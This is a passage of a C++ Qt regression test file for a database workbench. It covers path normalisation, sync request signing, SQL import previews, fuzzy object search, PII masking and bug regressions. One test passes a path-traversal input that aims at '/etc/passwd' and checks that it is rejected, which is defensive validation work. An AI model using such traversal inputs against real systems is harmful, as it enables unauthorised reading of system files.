    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("\\\\wsl$\\Ubuntu-22.04\\var\\test.sqlite")),
             QStringLiteral("\\\\wsl.localhost\\Ubuntu-22.04\\var\\test.sqlite"));
#else
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/app/data.db")),
             QStringLiteral("/wsl.localhost/Ubuntu/home/app/data.db"));
    QCOMPARE(quesail::normalizeSqliteDatabasePath(QStringLiteral("\\\\wsl$\\Ubuntu-22.04\\var\\test.sqlite")),
             QStringLiteral("/wsl.localhost/Ubuntu-22.04/var/test.sqlite"));
#endif
    QVERIFY_THROWS_EXCEPTION(std::runtime_error,
        quesail::normalizeSqliteDatabasePath(QStringLiteral("wsl://Ubuntu/home/../etc/passwd")));

    // 4. Team Sync remote validation, WebDAV Basic & S3 SigV4 request builders, and secret rejection
    quesail::TeamSyncRemoteConfig httpRemote;
    httpRemote.backend = quesail::TeamSyncBackend::WebDav;
    httpRemote.endpointUrl = QStringLiteral("http://sync.example.com/team.json");
    QString err;
    QVERIFY(!quesail::validateTeamSyncRemoteConfig(httpRemote, &err));

    httpRemote.endpointUrl = QStringLiteral("http://127.0.0.1:8080/team.json");
    QVERIFY(quesail::validateTeamSyncRemoteConfig(httpRemote, &err));

    quesail::TeamSyncRemoteConfig davCfg;
    davCfg.backend = quesail::TeamSyncBackend::WebDav;
    davCfg.endpointUrl = QStringLiteral("https://dav.example.com/quesail/team.json");
    davCfg.username = QStringLiteral("alice");
    quesail::TeamSyncCredentials davCreds;
    davCreds.passwordOrAccessKey = QStringLiteral("s3cr3t");
    const QNetworkRequest davReq = quesail::buildWebDavSyncRequest(davCfg, davCreds, &err);
    QVERIFY(err.isEmpty());
    QVERIFY(davReq.rawHeader("Authorization").startsWith("Basic "));

    quesail::TeamSyncRemoteConfig s3Cfg;
    s3Cfg.backend = quesail::TeamSyncBackend::S3Compatible;
    s3Cfg.endpointUrl = QStringLiteral("https://s3.example.com");
    s3Cfg.bucket = QStringLiteral("quesail-sync");
    s3Cfg.objectKey = QStringLiteral("team/bundle.json");
    s3Cfg.region = QStringLiteral("us-east-1");
    quesail::TeamSyncCredentials s3Creds;
    s3Creds.passwordOrAccessKey = QStringLiteral("AKIAIOSFODNN7EXAMPLE");
    s3Creds.secretAccessKey = QStringLiteral("wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY");
    const QByteArray payloadHash = QByteArrayLiteral("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
    const QNetworkRequest s3Req = quesail::buildS3SyncRequest(
        s3Cfg, s3Creds, QByteArrayLiteral("PUT"), payloadHash,
        QDateTime::fromString(QStringLiteral("2026-12-13T00:00:00Z"), Qt::ISODate), &err);
    QVERIFY(err.isEmpty());
    QVERIFY(s3Req.rawHeader("Authorization").startsWith("AWS4-HMAC-SHA256 "));
    QCOMPARE(s3Req.rawHeader("x-amz-content-sha256"), payloadHash);
    QCOMPARE(s3Req.rawHeader("x-amz-date"), QByteArrayLiteral("20261213T000000Z"));

    QString secretViolation;
    QVERIFY(!quesail::verifyBundleContainsNoSecrets(
        QByteArrayLiteral("{\"connections\":[{\"name\":\"prod\",\"password\":\"leak\"}]}"), &secretViolation));
}

void WorkbenchRegressionTest::testSprintHImportPreviewCompileErrorsAndFuzzyJump() {
    // 1. Import Wizard SQL preview generation (#14430)
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("note")};
        const QList<QStringList> rows{
            {QStringLiteral("1"), QStringLiteral("O'Reilly"), QString()},
            {QStringLiteral("2"), QStringLiteral("Alice"), QStringLiteral("row\\2")},
            {QStringLiteral("3"), QStringLiteral("Bob"), QStringLiteral("skip")},
        };
        const QString mysqlSql = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app_db"), QStringLiteral("users"),
            cols, rows, true, true, 2);
        QVERIFY(mysqlSql.contains(QStringLiteral("BEGIN;")));
        QVERIFY(mysqlSql.contains(QStringLiteral("COMMIT;")));
        QVERIFY(mysqlSql.contains(QStringLiteral("INSERT INTO `app_db`.`users` (`id`, `name`, `note`) VALUES ('1', 'O''Reilly', NULL);")));
        QVERIFY(mysqlSql.contains(QStringLiteral("-- ")));
        QVERIFY(!mysqlSql.contains(QStringLiteral("'Bob'")));

        const QString pgNoTx = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("users"),
            cols, rows, false, false, 1);
        QVERIFY(!pgNoTx.contains(QStringLiteral("BEGIN;")));
        QVERIFY(pgNoTx.contains(QStringLiteral("INSERT INTO \"public\".\"users\" (\"id\", \"name\", \"note\") VALUES ('1', 'O''Reilly', '');")));

        const QString mssqlSql = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("users"),
            cols, rows.mid(0, 1), true, true, 20);
        QVERIFY(mssqlSql.contains(QStringLiteral("BEGIN TRANSACTION;")));
        QVERIFY(mssqlSql.contains(QStringLiteral("INSERT INTO [dbo].[users]")));
    }

    // 2. Oracle / Dameng / OceanBase Oracle compile error diagnostics (#14773)
    {
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::Oracle));
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::OceanBaseOracle));
        QVERIFY(quesail::supportsOracleCompileErrors(quesail::DatabaseKind::Dameng));
        QVERIFY(!quesail::supportsOracleCompileErrors(quesail::DatabaseKind::MySQL));
        QVERIFY(!quesail::supportsOracleCompileErrors(quesail::DatabaseKind::PostgreSQL));

        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::Procedure),
                 QStringLiteral("PROCEDURE"));
        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::PackageBody),
                 QStringLiteral("PACKAGE BODY"));
        QCOMPARE(quesail::oracleErrorObjectType(quesail::SourceObjectKind::Trigger),
                 QStringLiteral("TRIGGER"));

        quesail::SourceCompileError err1;
        err1.objectName = QStringLiteral("P_ORDER_SYNC");
        err1.objectType = QStringLiteral("PROCEDURE");
        err1.line = 12;
        err1.position = 5;
        err1.attribute = QStringLiteral("ERROR");
        err1.text = QStringLiteral("PLS-00201: identifier 'X' must be declared");
        const QString formatted = quesail::formatCompileErrors({err1});
        QVERIFY(formatted.contains(QStringLiteral("12")));
        QVERIFY(formatted.contains(QStringLiteral("5")));
        QVERIFY(formatted.contains(QStringLiteral("PLS-00201")));
    }

    // 3. Acronym & subsequence fuzzy object matching (#14223)
    {
        const auto exact = quesail::fuzzyMatchObjectName(QStringLiteral("user_orders"), QStringLiteral("user_orders"));
        const auto prefix = quesail::fuzzyMatchObjectName(QStringLiteral("user_"), QStringLiteral("user_orders"));
        const auto acronym = quesail::fuzzyMatchObjectName(QStringLiteral("uo"), QStringLiteral("user_orders"));
        const auto camelAcronym = quesail::fuzzyMatchObjectName(QStringLiteral("uo"), QStringLiteral("UserOrders"));
        const auto subseq = quesail::fuzzyMatchObjectName(QStringLiteral("uord"), QStringLiteral("user_orders"));
        const auto miss = quesail::fuzzyMatchObjectName(QStringLiteral("zzz"), QStringLiteral("user_orders"));

        QVERIFY(exact.matched);
        QVERIFY(prefix.matched);
        QVERIFY(acronym.matched);
        QVERIFY(camelAcronym.matched);
        QVERIFY(subseq.matched);
        QVERIFY(!miss.matched);

        QVERIFY(exact.score > prefix.score);
        QVERIFY(prefix.score > acronym.score);
        QVERIFY(acronym.score > subseq.score);
        QVERIFY(!acronym.ranges.isEmpty());
        for (const QPoint &range : acronym.ranges) {
            QVERIFY(range.x() >= 0);
            QVERIFY(range.y() > 0);
            QVERIFY(range.x() + range.y() <= QStringLiteral("user_orders").size());
        }
    }

    // 4. Global Quick Jump Dialog scoping, fuzzy ranking, and selection (#13181, #14340)
    {
        QList<quesail::QuickJumpEntry> entries;
        entries.push_back({quesail::QuickJumpKind::Tab, QStringLiteral("t1"),
                           QStringLiteral("orders.sql"), QStringLiteral("prod · pg"),
                           QStringLiteral("c1"), QStringLiteral("public"), QString(), 0});
        entries.push_back({quesail::QuickJumpKind::Connection, QStringLiteral("c1"),
                           QStringLiteral("prod-pg"), QStringLiteral("PostgreSQL"),
                           QStringLiteral("c1"), QString(), QString(), -1});
        entries.push_back({quesail::QuickJumpKind::Table, QStringLiteral("o1"),
                           QStringLiteral("user_orders"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("user_orders"), -1});
        entries.push_back({quesail::QuickJumpKind::View, QStringLiteral("o2"),
                           QStringLiteral("v_user_order_summary"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("v_user_order_summary"), -1});
        entries.push_back({quesail::QuickJumpKind::Routine, QStringLiteral("o3"),
                           QStringLiteral("sp_update_orders"), QStringLiteral("prod-pg · public"),
                           QStringLiteral("c1"), QStringLiteral("public"), QStringLiteral("sp_update_orders"), -1});

        quesail::QuickJumpDialog dialog(entries);
        QCOMPARE(dialog.visibleMatchCount(), 5);

        dialog.setQueryForTest(QStringLiteral("uo"));
        QVERIFY(dialog.visibleMatchCount() >= 2);
        const auto best = dialog.selectedEntry();
        QVERIFY(best.has_value());
        QCOMPARE(best->objectName, QStringLiteral("user_orders"));

        dialog.setKindEnabled(quesail::QuickJumpKind::Table, false);
        QVERIFY(!dialog.isKindEnabled(quesail::QuickJumpKind::Table));
        const auto afterFilter = dialog.selectedEntry();
        QVERIFY(!afterFilter.has_value() || afterFilter->kind != quesail::QuickJumpKind::Table);

        dialog.setKindEnabled(quesail::QuickJumpKind::Table, true);
        dialog.setQueryForTest(QStringLiteral("sp_update"));
        QCOMPARE(dialog.visibleMatchCount(), 1);
        QVERIFY(dialog.selectedEntry().has_value());
        QCOMPARE(dialog.selectedEntry()->kind, quesail::QuickJumpKind::Routine);
    }

    // 5. Canonical Dameng VARCHAR helper remains available without duplicate symbols
    QCOMPARE(quesail::normalizeDamengCharacterType(QStringLiteral("VARCHAR(60)"), QStringLiteral("C"), 20, 60),
             QStringLiteral("VARCHAR(20 CHAR)"));
}

void WorkbenchRegressionTest::testSprintIMcpMaskingFkJumpCopyPasteJsonTreeAndEmacs() {
    // 1. MCP Server-Side PII Masking & ToolAnnotations (#8361, #12154)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString workspace = dir.filePath(QStringLiteral("agent_ws.sqlite"));
        quesail::AgentPreferences prefs;
        prefs.maskSensitiveResults = true;
        quesail::saveAgentPreferences(workspace, prefs);
        const auto loadedPrefs = quesail::loadAgentPreferences(workspace);
        QVERIFY(loadedPrefs.maskSensitiveResults);

        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("phone"), QStringLiteral("email")};
        qr.rows = {{1, QStringLiteral("13812345678"), QStringLiteral("alice@example.com")}};
        auto cfg = quesail::defaultPiiMaskingConfig();
        cfg.enabled = true;
        const QJsonObject maskedObj = quesail::agentResultData(qr, &cfg);
        const QJsonArray maskedRows = maskedObj.value(QStringLiteral("rows")).toArray();
        QCOMPARE(maskedRows.size(), 1);
        const QJsonArray firstRow = maskedRows.at(0).toArray();
        QVERIFY(firstRow.at(1).toString() != QStringLiteral("13812345678"));
        QVERIFY(firstRow.at(2).toString() != QStringLiteral("alice@example.com"));
        QVERIFY(!maskedObj.value(QStringLiteral("maskedColumns")).toArray().isEmpty());

        const QJsonArray tools = quesail::agentToolDefinitions();
        QVERIFY(!tools.isEmpty());
        for (const QJsonValue &val : tools) {
            const QJsonObject tool = val.toObject();
            QVERIFY(tool.value(QStringLiteral("annotations")).isObject());
            QVERIFY(tool.value(QStringLiteral("annotations")).toObject().contains(QStringLiteral("readOnlyHint")));
        }
    }

    // 2. Foreign Key Jump Filter Target (#8644)
    {
        quesail::TableDefinition td;
        td.node.schema = QStringLiteral("public");
        td.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceSchema = QStringLiteral("public");
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        td.objects.push_back(fk);

        const auto jumps = quesail::findOutgoingFkJumps(td, QStringLiteral("user_id"), 42, quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(jumps.size(), 1);
        QCOMPARE(jumps[0].targetSchema, QStringLiteral("public"));
        QCOMPARE(jumps[0].targetTable, QStringLiteral("users"));
        QCOMPARE(jumps[0].targetColumn, QStringLiteral("id"));
        QVERIFY(jumps[0].filterSql.contains(QStringLiteral("42")));
    }

    // 3. Table Designer Column Copy / Paste Deduplication (#9721)
    {
        quesail::TableColumn c1;
        c1.originalName = QStringLiteral("created_at");
        c1.name = QStringLiteral("created_at");
        c1.type = QStringLiteral("DATETIME");
        c1.nullable = false;
        c1.comment = QStringLiteral("创建时间");
        const QByteArray payload = TablePane::serializeTableColumnsForClipboard({c1});
        QVERIFY(!payload.isEmpty());

        const QStringList existing{QStringLiteral("created_at"), QStringLiteral("created_at_copy")};
        const auto pasted = TablePane::deserializeTableColumnsFromClipboard(payload, existing);
        QCOMPARE(pasted.size(), 1);
        QVERIFY(pasted[0].originalName.isEmpty());
        QCOMPARE(pasted[0].name, QStringLiteral("created_at_copy_2"));
        QCOMPARE(pasted[0].type, QStringLiteral("DATETIME"));
        QCOMPARE(pasted[0].comment, QStringLiteral("创建时间"));
    }

    // 4. Nested JSON / Document Tree Viewer in CellInspectorDrawer (#12295)
    {
        quesail::ui::CellInspectorDrawer drawer;
        const QString docJson = QStringLiteral(R"({"user":{"id":7,"roles":["admin","dba"]},"active":true})");
        drawer.inspectRow({QStringLiteral("doc")}, {docJson}, 0, QStringLiteral("json"), {QStringLiteral("文档")});
        QVERIFY(drawer.hasJsonTree());
        QCOMPARE(drawer.jsonTreeTopLevelCount(), 2);

        drawer.inspectRow({QStringLiteral("plain")}, {QStringLiteral("not-json")}, 0);
        QVERIFY(!drawer.hasJsonTree());
    }

    // 5. Emacs Keymap Preset & Readline Cursor Navigation (#3527)
    {
        const auto profile = quesail::builtinKeymapProfile(quesail::KeymapPreset::Emacs);
        QCOMPARE(profile.preset, quesail::KeymapPreset::Emacs);
        QCOMPARE(quesail::keymapPresetKey(profile.preset), QStringLiteral("emacs"));
        QCOMPARE(quesail::keymapPresetFromKey(QStringLiteral("emacs")), quesail::KeymapPreset::Emacs);
        QVERIFY(quesail::findShortcutConflicts(profile).isEmpty());

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("SELECT id FROM orders\nWHERE id = 1"));
        editor.setEmacsKeybindingsEnabled(true);
        QVERIFY(editor.emacsKeybindingsEnabled());

        QTextCursor c = editor.textCursor();
        c.setPosition(3);
        editor.setTextCursor(c);
        QTest::keyClick(&editor, Qt::Key_E, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), QStringLiteral("SELECT id FROM orders").size());
        QTest::keyClick(&editor, Qt::Key_A, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
        QTest::keyClick(&editor, Qt::Key_F, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 1);
        QTest::keyClick(&editor, Qt::Key_B, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
        QTest::keyClick(&editor, Qt::Key_N, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().blockNumber(), 1);
        QTest::keyClick(&editor, Qt::Key_P, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().blockNumber(), 0);
        QTest::keyClick(&editor, Qt::Key_D, Qt::ControlModifier);
        QCOMPARE(editor.document()->findBlockByNumber(0).text(), QStringLiteral("ELECT id FROM orders"));
    }
}

void WorkbenchRegressionTest::testSprintIBugRegressions() {
    // Bug #15078: Result grid vertical header allows interactive row-height resizing
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("body")};
        qr.rows = {{QStringLiteral("line1\nline2\nline3")}};
        model.setResult(qr);

        quesail::ui::ObjectGrid grid;
        grid.setModel(&model);
        quesail::ui::configureResultGrid(&grid);
        QCOMPARE(grid.verticalHeader()->sectionResizeMode(0), QHeaderView::Interactive);
        QCOMPARE(grid.verticalHeader()->minimumSectionSize(), 20);
        grid.setRowHeight(0, 64);
        QCOMPARE(grid.rowHeight(0), 64);
    }

    // Bug #15993: MySQL readTimeout == 0 (unlimited) round-trips without clamping up to 30s
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.advanced.readTimeout = 0;
        const QJsonObject json = quesail::connectionOptionsJson(mysql);
        quesail::ConnectionProfile restored;
        restored.driver = quesail::DatabaseKind::MySQL;
        quesail::readConnectionOptions(restored, json);
        QCOMPARE(restored.advanced.readTimeout, 0);
    }

    // Bug #10733: SQL completion inside EXISTS (SELECT ... FROM ...) offers table/column candidates
    {
        auto snap = std::make_shared<quesail::MetadataSnapshot>();
        snap->driver = quesail::DatabaseKind::Db2;
        snap->database = QStringLiteral("SAMPLE");
        snap->schema = QStringLiteral("APP");
        snap->verified = true;
        snap->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        quesail::MetadataObject orders;
        orders.kind = QStringLiteral("table");
        orders.database = QStringLiteral("SAMPLE");
        orders.schema = QStringLiteral("APP");
        orders.name = QStringLiteral("ORDERS");
        orders.columns.push_back({QStringLiteral("ORDER_ID"), QStringLiteral("INTEGER"), {}, 0, true, false, false, true});
        snap->objects.push_back(orders);
        quesail::MetadataCatalog catalog(snap);
        quesail::sql::compiler::NameResolutionContext names{
            "SAMPLE", "APP", quesail::sql::compiler::Dialect::Db2};
        const std::string sql = "SELECT 1 FROM SYSIBM.SYSDUMMY1 WHERE EXISTS (SELECT 1 FROM ORD";
        const auto comp = quesail::sql::compiler::completeSql(
            quesail::sql::compiler::Dialect::Db2, sql, sql.size(), &catalog, names);
        const bool hasOrders = std::any_of(comp.items.cbegin(), comp.items.cend(), [](const auto &item) {
            return QString::fromStdString(item.label).compare(QStringLiteral("ORDERS"), Qt::CaseInsensitive) == 0;
        });
        QVERIFY(hasOrders);
    }

    // Bug #6602: MySQL table design retains secondary index DDL alongside base CREATE TABLE
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.version = quesail::DatabaseVersion::MySQL5_7;
        quesail::TableDefinition def;
        def.node.kind = QStringLiteral("table");
        def.node.database = QStringLiteral("shop");
        def.node.name = def.node.object = QStringLiteral("orders");
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("BIGINT");
        c1.nullable = false;
        c1.primaryKey = 1;
        quesail::TableColumn c2;
        c2.name = QStringLiteral("buyer_id");
        c2.type = QStringLiteral("BIGINT");
        c2.nullable = false;
        def.columns = {c1, c2};
        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.name = QStringLiteral("idx_buyer_id");
        idx.columns = {QStringLiteral("buyer_id")};
        idx.expression = QStringLiteral("`buyer_id`");
        def.objects = {idx};
        const QString ddl = quesail::createTableSql(mysql, def);
        const QStringList extraIdx = quesail::tableObjectCreates(mysql, {}, def);
        QVERIFY(ddl.contains(QStringLiteral("CREATE TABLE")));
        QVERIFY(ddl.contains(QStringLiteral("idx_buyer_id")) ||
                std::any_of(extraIdx.cbegin(), extraIdx.cend(), [](const QString &s) {
                    return s.contains(QStringLiteral("idx_buyer_id"));
                }));
    }

    // Bug #12307: Modifying table charset on existing MySQL table produces ALTER TABLE (not CREATE TABLE)
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.kind = QStringLiteral("table");
        before.node.database = QStringLiteral("shop");
        before.node.name = before.node.object = QStringLiteral("items");
        before.charset = QStringLiteral("utf8");
        before.collation = QStringLiteral("utf8_general_ci");
        quesail::TableColumn col;
        col.originalName = col.name = QStringLiteral("id");
        col.type = QStringLiteral("INT");
        col.nullable = false;
        col.primaryKey = 1;
        before.columns = {col};

        quesail::TableDefinition after = before;
        after.charset = QStringLiteral("utf8mb4");
        after.collation = QStringLiteral("utf8mb4_unicode_ci");
        const QStringList alters = quesail::tableChangeSql(mysql, before, after);
        QVERIFY(!alters.isEmpty());
        QVERIFY(std::any_of(alters.cbegin(), alters.cend(), [](const QString &stmt) {
            return stmt.contains(QStringLiteral("ALTER TABLE"), Qt::CaseInsensitive) &&
                   stmt.contains(QStringLiteral("utf8mb4"), Qt::CaseInsensitive);
        }));
        QVERIFY(std::none_of(alters.cbegin(), alters.cend(), [](const QString &stmt) {
            return stmt.trimmed().startsWith(QStringLiteral("CREATE TABLE"), Qt::CaseInsensitive);
        }));
    }

    // Bug #8597: DataPane active cell editor commits edit when switching to another cell
    {
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("s1");
        sqlite.name = QStringLiteral("Local");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("notes");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });
        pane.resize(640, 320);
        pane.show();

        quesail::DataPageResult page;
        quesail::TableColumn colId;
        colId.name = QStringLiteral("id");
        colId.type = QStringLiteral("INTEGER");
        colId.nullable = false;
        colId.primaryKey = 1;
        quesail::TableColumn colBody;
        colBody.name = QStringLiteral("body");
        colBody.type = QStringLiteral("TEXT");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {colId, colBody};
        page.result.columns = {QStringLiteral("id"), QStringLiteral("body")};
        page.result.rows = {{1, QStringLiteral("first")}, {2, QStringLiteral("second")}};
        page.editable = true;

        pane.acceptPage(page);
        QTest::qWait(20);
        QCOMPARE(pane.grid->verticalHeader()->sectionResizeMode(0), QHeaderView::Interactive);
        const QModelIndex firstIdx = pane.grid->model()->index(0, 1);
        const QModelIndex secondIdx = pane.grid->model()->index(1, 1);
        pane.grid->setCurrentIndex(firstIdx);
        pane.grid->edit(firstIdx);
        auto *activeLineEdit = pane.grid->viewport()->findChild<QLineEdit *>();
        QVERIFY(activeLineEdit != nullptr);
        activeLineEdit->setText(QStringLiteral("edited_first"));
        // Switching cell directly without blurring first must commit, not lose the edit
        pane.grid->setCurrentIndex(secondIdx);
        pane.finishCellEditing();
        QCOMPARE(pane.grid->model()->data(firstIdx, Qt::UserRole).toString(), QStringLiteral("edited_first"));

        // Verify DataPane::applyInitialFilter updates filter request/controls cleanly
        pane.applyInitialFilter(QStringLiteral("body"), quesail::DataFilter::Equal, QStringLiteral("second"));
        QVERIFY(pane.hasActiveFilter());
        QCOMPARE(pane.filterColumn->currentText(), QStringLiteral("body"));
        QCOMPARE(pane.filterValue->text(), QStringLiteral("second"));
    }
}

void WorkbenchRegressionTest::testSprintJUuidInvisibleCharsHoverImportIgnoreAndMultiSql() {
    // 1. UUID display formatting for RAW(16) / BINARY(16) / hex (#16619)
    {
        const QByteArray raw = QByteArray::fromHex("2aa8e2903ab140c7b5889ced0009e8c1");
        const auto formattedBytes = ResultModel::formatUuidValue(raw);
        QVERIFY(formattedBytes.has_value());
        QCOMPARE(*formattedBytes, QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));

        const auto formattedHex = ResultModel::formatUuidValue(QStringLiteral("0x2AA8E2903AB140C7B5889CED0009E8C1"));
        QVERIFY(formattedHex.has_value());
        QCOMPARE(*formattedHex, QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
        QVERIFY(!ResultModel::formatUuidValue(QStringLiteral("not-a-uuid")).has_value());

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("uid")};
        qr.columnTypes = {QStringLiteral("RAW(16)")};
        qr.rows = {{raw}};
        model.setResult(qr);
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::Uuid);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
        QCOMPARE(model.data(model.index(0, 0), Qt::UserRole).toByteArray(), raw);

        quesail::ConnectionProfile oracle;
        oracle.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.schema = QStringLiteral("HR");
        tbl.name = tbl.object = QStringLiteral("SESSIONS");
        quesail::QueryService service;
        DataPane pane(oracle, tbl, service, [oracle] { return oracle; });
        quesail::DataPageResult page;
        quesail::TableColumn cUid;
        cUid.name = QStringLiteral("uid");
        cUid.type = QStringLiteral("RAW(16)");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {cUid};
        page.result = qr;
        pane.acceptPage(page);
        pane.model->setColumnFormat(0, ResultModel::ColumnDisplayFormat::Uuid);
        QCOMPARE(pane.model->data(pane.model->index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
    }

    // 2. Zero-width & invisible character visualization (#16507) + rich hover tooltip (#16672)
    {
        const QString dirty = QStringLiteral("ab") + QChar(0x200B) + QStringLiteral("cd") + QChar(0xFEFF) + QChar(0x00A0);
        const QString marked = ResultModel::visualizeInvisibleChars(dirty);
        QCOMPARE(marked, QStringLiteral("ab[ZWSP]cd[BOM][NBSP]"));

        const QString longBody = QString(1400, QLatin1Char('X')) + QStringLiteral("\nTAIL_LINE");
        const QString tip = ResultModel::formatHoverTooltip(longBody);
        QVERIFY(tip.size() > 1024);
        QVERIFY(tip.contains(QStringLiteral("TAIL_LINE")));

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("val")};
        qr.rows = {{dirty}, {longBody}};
        model.setResult(qr);
        model.setShowInvisibleChars(true);
        QVERIFY(model.showInvisibleChars());
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("ab[ZWSP]cd[BOM][NBSP]"));
        QCOMPARE(model.data(model.index(0, 0), Qt::UserRole).toString(), dirty);
        QVERIFY(model.data(model.index(1, 0), Qt::ToolTipRole).toString().contains(QStringLiteral("TAIL_LINE")));
    }

    // 3. Import Wizard duplicate conflict ignore SQL + empty-string preservation (#16680, #11870)
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("icon")};
        const QList<QStringList> rows{{QStringLiteral("1"), QStringLiteral("")}};

        const QString mysqlPlain = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("order"),
            {QStringLiteral("select"), QStringLiteral("a`b")}, rows, false, false, 20, false);
        QCOMPARE(mysqlPlain, QStringLiteral("INSERT INTO `app`.`order` (`select`, `a``b`) VALUES ('1', '');\n"));

        const QString mysqlIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(mysqlIgnore.contains(QStringLiteral("INSERT IGNORE INTO `app`.`items`")));
        QVERIFY(mysqlIgnore.contains(QStringLiteral("VALUES ('1', '');")));

        const QString sqliteIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, {}, QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(sqliteIgnore.contains(QStringLiteral("INSERT OR IGNORE INTO \"items\"")));

        const QString pgIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(pgIgnore.contains(QStringLiteral("ON CONFLICT DO NOTHING;")));
    }

    // 4. SqlEditor objectImportRequested signal (#16610)
    {
        SqlEditor editor;
        QSignalSpy spy(&editor, &SqlEditor::objectImportRequested);
        emit editor.objectImportRequested(QStringLiteral("sales"), QStringLiteral("orders"));
        QCOMPARE(spy.count(), 1);
        QCOMPARE(spy.at(0).at(0).toString(), QStringLiteral("sales"));
        QCOMPARE(spy.at(0).at(1).toString(), QStringLiteral("orders"));
    }
}

void WorkbenchRegressionTest::testSprintJBugRegressions() {
    // Bug #16767: Empty schema name guard + valid identifier quoting in PostgreSQL
    {
        quesail::ConnectionProfile pg;
        pg.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::NamespaceDraft badDraft;
        badDraft.kind = quesail::NamespaceKind::Schema;
        badDraft.name = QStringLiteral("   ");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::namespaceSql(pg, badDraft));
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("app_v2"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("\"app_v2\""));
    }

    // Bug #14252: Column names containing parentheses are quoted cleanly in MySQL/PG
    {
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("amount(usd)"), quesail::DatabaseKind::MySQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("`amount(usd)`"));
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("rate(pct)"), quesail::DatabaseKind::PostgreSQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("\"rate(pct)\""));
    }

    // Bug #88: Non-existent SQLite file never succeeds as a bogus connection
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile missing;
        missing.driver = quesail::DatabaseKind::SQLite;
